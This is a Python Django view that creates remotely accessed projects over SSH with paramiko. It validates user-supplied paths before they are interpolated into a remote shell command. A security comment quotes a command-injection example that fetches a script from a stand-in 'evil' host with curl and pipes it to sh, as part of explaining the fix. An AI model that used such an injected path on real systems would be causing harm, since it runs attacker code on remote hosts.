#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
Project Create TRIP View

Create TRIP projects with on-demand SSH access (no mount, no local copy).
Inspired by Emacs TRAMP — Transparent Remote Interaction Protocols.
"""

import logging

import paramiko
from django.contrib import messages
from django.shortcuts import redirect
from django.utils import timezone
from django.utils.html import format_html
from django.utils.translation import gettext, gettext_noop

from ...models import Project, RemoteCredential
from ...ssh_safety import validate_remote_path
from .create_helpers import report_creation_failure

logger = logging.getLogger(__name__)


def create_trip_project(request, name, description, remote_credential_id, remote_path):
    """
    Create a TRIP project (on-demand SSH, no mount, no local copy).

    Args:
        request: HTTP request
        name: Project name
        description: Project description
        remote_credential_id: ID of RemoteCredential to use
        remote_path: Absolute path on remote system
    """
    if not all([name, remote_credential_id, remote_path]):
        messages.error(request, gettext("All fields are required for TRIP projects"))
        return redirect("project_create")

    # SECURITY: remote_path is interpolated into a command that runs on the
    # remote host — `test -d "{remote_path}"` in _test_trip_connection below.
    # Double quotes do NOT stop command substitution, so `/tmp/$(curl
    # http://evil|sh)` executes there. Reject shell metacharacters BEFORE any
    # of that. Fail loud.
    #
    # This is the same sink, with the same wording, that create_remote.py
    # already guards — TRIP was simply missed when ssh_safety was rolled out
    # across the other 8 sinks. The blast radius is narrower than it looks
    # (the command lands on the remote host the caller reached with their OWN
    # RemoteCredential, so it is neither our host nor cross-tenant, and the
    # residual is closer to self-inflicted DoS), which is exactly why it
    # survived: it read as low severity and stayed open while the class it
    # belongs to was declared closed. A partially-closed class invites
    # "we fixed that already", so the last member is worth the three lines.
    from django.core.exceptions import ValidationError

    try:
        validate_remote_path(remote_path)
    except ValidationError as exc:
        messages.error(request, "; ".join(exc.messages))
        return redirect("project_create")

    # Get remote credential
    try:
        credential = RemoteCredential.objects.get(
            id=remote_credential_id, user=request.user
        )
    except RemoteCredential.DoesNotExist:
        messages.error(request, gettext("Invalid remote credential selected"))
        return redirect("project_create")

    # Validate project name
    is_valid, error_message = Project.validate_repository_name(name)
    if not is_valid:
        messages.error(request, error_message)
        return redirect("project_create")

    # Check uniqueness
    if Project.objects.filter(name=name, owner=request.user).exists():
        messages.error(
            request,
            gettext(
                'You already have a project named "%(name)s". Please choose a different name.'
            )
            % {"name": name},
        )
        return redirect("project_create")

    # Generate slug
    slug = Project.generate_unique_slug(name, owner=request.user)

    # Test SSH connection via paramiko
    if not _test_trip_connection(request, credential, remote_path):
        return redirect("project_create")

    # Create project + config
    return _create_trip_project_db(
        request, name, description, credential, remote_path, slug
    )


def _test_trip_connection(request, credential, remote_path):
    """
    Test SSH connection via paramiko.

    Returns True if successful, False otherwise.
    """
    logger.info("Testing TRIP SSH connection via paramiko")

    try:
        client = paramiko.SSHClient()
        client.set_missing_host_key_policy(paramiko.AutoAddPolicy())

        client.connect(
            hostname=credential.ssh_host,
            port=credential.ssh_port,
            username=credential.ssh_username,
            key_filename=credential.private_key_path,
            timeout=10,
        )

        # Test if remote path exists
        stdin, stdout, stderr = client.exec_command(
            f'test -d "{remote_path}" && echo OK || echo NOT_FOUND'
        )
        result = stdout.read().decode().strip()

        if result == "NOT_FOUND":
            messages.warning(
                request,
                format_html(
                    gettext(
                        "Remote directory not found: <code>{path}</code><br>"
                        "It will be accessible once created on the remote system."
                    ),
                    path=remote_path,
                ),
            )

        client.close()
        return True

    except paramiko.AuthenticationException:
        messages.error(
            request,
            gettext(
                "SSH authentication failed to %(username)s@%(host)s using key: %(path)s. Ensure the public key is in the remote ~/.ssh/authorized_keys."
            )
            % {
                "username": credential.ssh_username,
                "host": credential.ssh_host,
                "path": credential.private_key_path,
            },
        )
        return False
    except paramiko.SSHException as e:
        messages.error(
            request,
            gettext("SSH error connecting to %(host)s: %(error)s")
            % {"host": credential.ssh_host, "error": e},
        )
        return False
    except TimeoutError:
        messages.error(
            request,
            gettext(
                "SSH connection timeout to %(host)s:%(port)s. Check your network and remote host."
            )
            % {"host": credential.ssh_host, "port": credential.ssh_port},
        )
        return False
    except Exception as e:
        messages.error(
            request, gettext("Connection test failed: %(error)s") % {"error": e}
        )
        return False


def _create_trip_project_db(request, name, description, credential, remote_path, slug):
    """Create TRIP project in database."""
    try:
        from ...models import RemoteProjectConfig

        project = Project.objects.create(
            name=name,
            slug=slug,
            description=description,
            owner=request.user,
            project_type="remote",
            visibility="private",
        )

        RemoteProjectConfig.objects.create(
            project=project,
            ssh_host=credential.ssh_host,
            ssh_port=credential.ssh_port,
            ssh_username=credential.ssh_username,
            remote_credential=credential,
            remote_path=remote_path,
            connection_mode="trip",
        )

        # Update credential last used timestamp
        credential.last_used_at = timezone.now()
        credential.save()

        logger.info(
            f"TRIP project created: {request.user.username}/{slug} "
            f"-> {credential.ssh_username}@{credential.ssh_host}:{remote_path}"
        )

        messages.success(
            request,
            format_html(
                gettext(
                    'TRIP project "{name}" created!<br>SSH: {username}@{host}:{path}'
                ),
                name=name,
                username=credential.ssh_username,
                host=credential.ssh_host,
                path=remote_path,
            ),
        )

        return redirect(
            "project_app:detail",
            username=request.user.username,
            slug=slug,
        )

    except Exception as e:
        report_creation_failure(
            request, gettext_noop("Failed to create the TRIP project."), e
        )
        return redirect("project_create")


# EOF
